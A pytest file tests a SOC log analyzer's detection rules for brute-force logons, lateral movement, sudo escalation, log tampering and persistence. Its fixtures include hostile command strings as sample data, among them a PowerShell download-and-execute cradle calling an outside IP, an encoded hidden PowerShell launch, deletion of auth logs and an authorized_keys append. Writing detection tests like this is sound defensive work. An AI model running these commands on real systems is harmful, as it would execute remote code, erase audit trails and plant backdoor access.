from __future__ import annotations

from soc_analyzer.models import Severity
from soc_analyzer.rules import builtin_rules
from soc_analyzer.rules.generic import UncommonProcessPath
from soc_analyzer.rules.linux import (
    CronPersistence,
    LinuxUserCreated,
    LogTampering,
    SshBruteForce,
    SshKeyAdded,
    SshLoginAfterFailures,
    SudoEscalation,
)
from soc_analyzer.rules.windows import (
    AccountLockout,
    FailedLogonBruteForce,
    LateralMovement,
    LogonAfterFailures,
    NewUserCreated,
    PrivilegedGroupChange,
    SecurityLogCleared,
    SuspiciousPowerShell,
)

from .conftest import make_event


def failures(count, user="administrator", ip="10.0.0.5", step=1.0):
    return [make_event(i * step, action="logon_failed", user=user, source_ip=ip) for i in range(count)]


def test_brute_force_fires_at_threshold():
    alerts = FailedLogonBruteForce().evaluate(failures(5))
    assert len(alerts) == 1
    assert alerts[0].count == 5
    assert alerts[0].source_ip == "10.0.0.5"
    assert alerts[0].severity is Severity.HIGH


def test_brute_force_needs_threshold():
    assert FailedLogonBruteForce().evaluate(failures(4)) == []


def test_brute_force_ignores_spread_attempts():
    events = [make_event(i * 30, action="logon_failed", user="bob", source_ip="10.0.0.9") for i in range(6)]
    assert FailedLogonBruteForce().evaluate(events) == []


def test_logon_after_failures():
    events = failures(4) + [make_event(5, action="logon_success", user="administrator", source_ip="10.0.0.5")]
    alerts = LogonAfterFailures().evaluate(events)
    assert len(alerts) == 1
    assert alerts[0].count == 5
    assert alerts[0].last_seen == events[-1].timestamp


def test_logon_after_failures_outside_window():
    events = failures(4) + [make_event(90, action="logon_success", user="administrator")]
    assert LogonAfterFailures().evaluate(events) == []


def test_log_cleared():
    alerts = SecurityLogCleared().evaluate([make_event(action="log_cleared", host="FS02")])
    assert len(alerts) == 1
    assert alerts[0].severity is Severity.CRITICAL


def test_suspicious_powershell_indicators():
    rule = SuspiciousPowerShell()
    encoded = make_event(
        action="process_start",
        process="powershell.exe",
        command="powershell.exe -nop -w hidden -enc SQBFAFgA",
    )
    download = make_event(
        action="process_start",
        process="powershell.exe",
        command="IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.7/a.ps1')",
    )
    benign = make_event(action="process_start", process="powershell.exe", command="Get-ChildItem C:\\Temp")
    assert len(rule.evaluate([encoded])) == 1
    assert len(rule.evaluate([download])) == 1
    assert rule.evaluate([benign]) == []


def test_new_user_and_privileged_group():
    assert len(NewUserCreated().evaluate([make_event(action="account_created", user="helpdesk_tmp")])) == 1
    assert len(PrivilegedGroupChange().evaluate([make_event(action="group_member_added", user="helpdesk_tmp")])) == 1


def test_account_lockouts_need_repeats():
    rule = AccountLockout()
    assert rule.evaluate([make_event(i * 5, action="account_locked", user="svc") for i in range(3)])
    assert rule.evaluate([make_event(i * 5, action="account_locked", user="svc") for i in range(2)]) == []


def test_lateral_movement_across_hosts():
    events = [
        make_event(i * 3, action="logon_success", source_ip="10.0.0.5", host=host, logon_type="3")
        for i, host in enumerate(["DC01", "WS-014", "FS02"])
    ]
    alerts = LateralMovement().evaluate(events)
    assert len(alerts) == 1
    assert alerts[0].count == 3


def test_lateral_movement_needs_three_hosts():
    events = [
        make_event(i * 3, action="logon_success", source_ip="10.0.0.5", host=host, logon_type="3")
        for i, host in enumerate(["DC01", "WS-014"])
    ]
    assert LateralMovement().evaluate(events) == []


def test_ssh_brute_force_and_success():
    fails = [
        make_event(i, action="ssh_login_failed", user="root", source_ip="203.0.113.44", host="web01")
        for i in range(6)
    ]
    assert len(SshBruteForce().evaluate(fails)) == 1
    success = make_event(7, action="ssh_login_success", user="root", source_ip="203.0.113.44", host="web01")
    alerts = SshLoginAfterFailures().evaluate(fails + [success])
    assert len(alerts) == 1
    assert alerts[0].severity is Severity.CRITICAL


def test_ssh_success_from_other_address_is_ignored():
    fails = [
        make_event(i, action="ssh_login_failed", user="root", source_ip="203.0.113.44")
        for i in range(6)
    ]
    success = make_event(7, action="ssh_login_success", user="root", source_ip="10.10.2.9")
    assert SshLoginAfterFailures().evaluate(fails + [success]) == []


def test_sudo_escalation_flags_privileged_commands_only():
    rule = SudoEscalation()
    root_shell = make_event(
        action="sudo_command", user="deploy", host="web01", command="/bin/bash", extra={"target_user": "root"}
    )
    routine = make_event(
        action="sudo_command", user="deploy", host="web01", command="/usr/bin/apt update", extra={"target_user": "root"}
    )
    assert len(rule.evaluate([root_shell])) == 1
    assert rule.evaluate([routine]) == []


def test_sudo_escalation_groups_by_account():
    events = [
        make_event(i, action="sudo_command", user="deploy", host="web01", command="/bin/bash", extra={"target_user": "root"})
        for i in range(3)
    ]
    alerts = SudoEscalation().evaluate(events)
    assert len(alerts) == 1
    assert alerts[0].count == 3


def test_user_created_and_cron():
    assert len(LinuxUserCreated().evaluate([make_event(action="user_created", user="backup-ops")])) == 1
    assert len(CronPersistence().evaluate([make_event(action="cron_modified", user="root")])) == 1


def test_log_tampering_patterns():
    rule = LogTampering()
    assert rule.evaluate([make_event(action="sudo_command", command="/bin/sh -c rm -rf /var/log/auth.log")])
    assert rule.evaluate([make_event(action="sudo_command", command="history -c")])
    assert rule.evaluate([make_event(action="sudo_command", command="ls /var/log")]) == []


def test_ssh_authorized_keys():
    rule = SshKeyAdded()
    assert rule.evaluate([make_event(command="tee -a /home/deploy/.ssh/authorized_keys")])
    assert rule.evaluate([make_event(command="tee -a /home/deploy/notes.txt")]) == []


def test_uncommon_process_path():
    rule = UncommonProcessPath()
    temp = make_event(action="process_start", host="PC1", user="a", path="C:\\Users\\Public\\svchost.exe")
    linux_temp = make_event(action="process_start", host="web01", user="a", path="/tmp/.cache/payload.py")
    normal = make_event(action="process_start", host="PC1", user="a", path="C:\\Program Files\\App\\app.exe")
    assert len(rule.evaluate([temp])) == 1
    assert len(rule.evaluate([linux_temp])) == 1
    assert rule.evaluate([normal]) == []


def test_rule_metadata_is_complete():
    rules = builtin_rules()
    assert len(rules) == 16
    ids = [rule.id for rule in rules]
    assert len(ids) == len(set(ids))
    for rule in rules:
        assert rule.id and rule.title and rule.description and rule.recommendation
        assert rule.technique.startswith("T")
        assert rule.technique_name
        assert isinstance(rule.severity, Severity)
